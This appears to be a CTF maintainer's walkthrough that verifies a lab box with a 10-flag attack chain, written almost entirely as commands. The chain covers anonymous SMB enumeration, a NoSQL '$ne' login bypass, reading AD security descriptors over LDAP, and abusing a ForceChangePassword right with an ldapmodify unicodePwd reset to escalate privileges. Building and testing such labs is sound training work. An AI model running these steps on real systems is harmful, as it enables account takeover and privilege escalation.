# domainzero-expert-directory — live-platform walkthrough

Verified for real on 2026-12-18: built both images (`directory` and
`search-intranet`), provisioned a real per-team instance through a
live `ctf-orchestrator`, and walked the complete 10-flag chain for
real -- a genuine NoSQL ($ne) auth-bypass login, a real AD
ForceChangePassword ACL abuse (raw LDAPS `ldapmodify` writing
`unicodePwd`, no prior credential on the target account at all, no
samba-tool/server shell), and confirmed the ACE is genuinely scoped
(jcarter cannot do the same thing to Administrator, and the two
escalation-tier SMB shares genuinely deny jcarter). All 10 flags
matched the platform's own HMAC derivation exactly. No bugs found in
the box; `tests/test_phase20_domainzero_expert_directory.py` (docker
backend) passes cleanly, all 9 tests. (One run hit the same transient
"provisioning failed" 500 on `test_cross_team_flag_isolation` seen
elsewhere in this sweep under rapid repeated create/destroy; retried
in isolation and passed, so not a real bug in this box.)

## Verified chain

```
# Flags 1-2: anonymous SMB recon on directory's "staff-notices" share
smbclient //<host>/staff-notices -p <smb_port> -N -c "get welcome.txt -"
smbclient //<host>/staff-notices -p <smb_port> -N -c "get app-rollout.txt -"
# -> points at a second internal host, "search-intranet"

# Flag 3: search-intranet has no published port of its own -- reached
# only through directory's own TCP relay (relay port -> search-intranet:5000)
curl http://<host>:<relay_port>/

# Flag 4: a NoSQL operator-injection auth bypass on /login
curl -X POST http://<host>:<relay_port>/login -H 'Content-Type: application/json' \
    -d '{"username": "jcarter", "password": {"$ne": null}}'
# -> logs in with no real password, hands back jcarter's real AD password too

# Flag 5: as jcarter, discover the ForceChangePassword ACE on svc-reports
# -- a plain unscoped nTSecurityDescriptor read returns nothing; the
# real Microsoft SD_FLAGS control (DACL-only, OID 1.2.840.113556.1.4.801)
# is required to see it
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=jcarter,CN=Users,DC=domainzero,DC=local" -w '<jcarter_password>' \
    -b "DC=domainzero,DC=local" "(sAMAccountName=svc-reports)" description
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=jcarter,CN=Users,DC=domainzero,DC=local" -w '<jcarter_password>' \
    -E '1.2.840.113556.1.4.801=::MAMCAQQ=' -t \
    -b "DC=domainzero,DC=local" "(sAMAccountName=svc-reports)" nTSecurityDescriptor
# -> raw SD bytes contain the User-Force-Change-Password extended-right
#    GUID (709529006d24d011a76800aa006e0529, little-endian on the wire)

# Flags 6-9: the exploit -- force-change svc-reports's password with
# ONLY that ACE, no prior svc-reports credential, via a real unicodePwd
# MODIFY_REPLACE (the standard AD "admin reset" write)
python3 -c "
import base64
pw = '\"NewPassword123!\"'.encode('utf-16-le')
print(base64.b64encode(pw).decode())
" # -> paste into the LDIF below as unicodePwd::

cat > reset.ldif <<EOF
dn: CN=svc-reports,CN=Users,DC=domainzero,DC=local
changetype: modify
replace: unicodePwd
unicodePwd:: <base64 from above>
EOF
LDAPTLS_REQCERT=never ldapmodify -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=jcarter,CN=Users,DC=domainzero,DC=local" -w '<jcarter_password>' -f reset.ldif

# Proof: svc-reports's own escalation-tier shares, now reachable
smbclient //<host>/reports-archive -p <smb_port> -U 'svc-reports%NewPassword123!' -c "get readme.txt -"
smbclient //<host>/reports-archive -p <smb_port> -U 'svc-reports%NewPassword123!' -c "get quarterly-notes.txt -"
smbclient //<host>/it-vault -p <smb_port> -U 'svc-reports%NewPassword123!' -c "get handoff.txt -"
smbclient //<host>/it-vault -p <smb_port> -U 'svc-reports%NewPassword123!' -c "get closing-note.txt -"

# Flag 10 (AD-native finale): "Domain Admins"'s own info attribute,
# reached as svc-reports -- the identity earned via the ACL abuse
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=svc-reports,CN=Users,DC=domainzero,DC=local" -w 'NewPassword123!' \
    -b "DC=domainzero,DC=local" "(cn=Domain Admins)" info
```

Every flag value is `HLC{<10 hex chars>}`, independently cross-checked
against `hmac.new(team_secret, f"domainzero-expert-directory:{n}", hashlib.sha256).hexdigest()[:10]`
for the `team_secret` the orchestrator was given at instance-create
time -- confirming a live submission on the real platform accepts
these. The LDAP steps are easiest run from a disposable container with
`--network host` (e.g. `docker run --rm --network host alpine sh -c
'apk add --no-cache openldap-clients && ...'`) rather than needing
`ldapsearch`/`ldapmodify` pre-installed on your own machine.
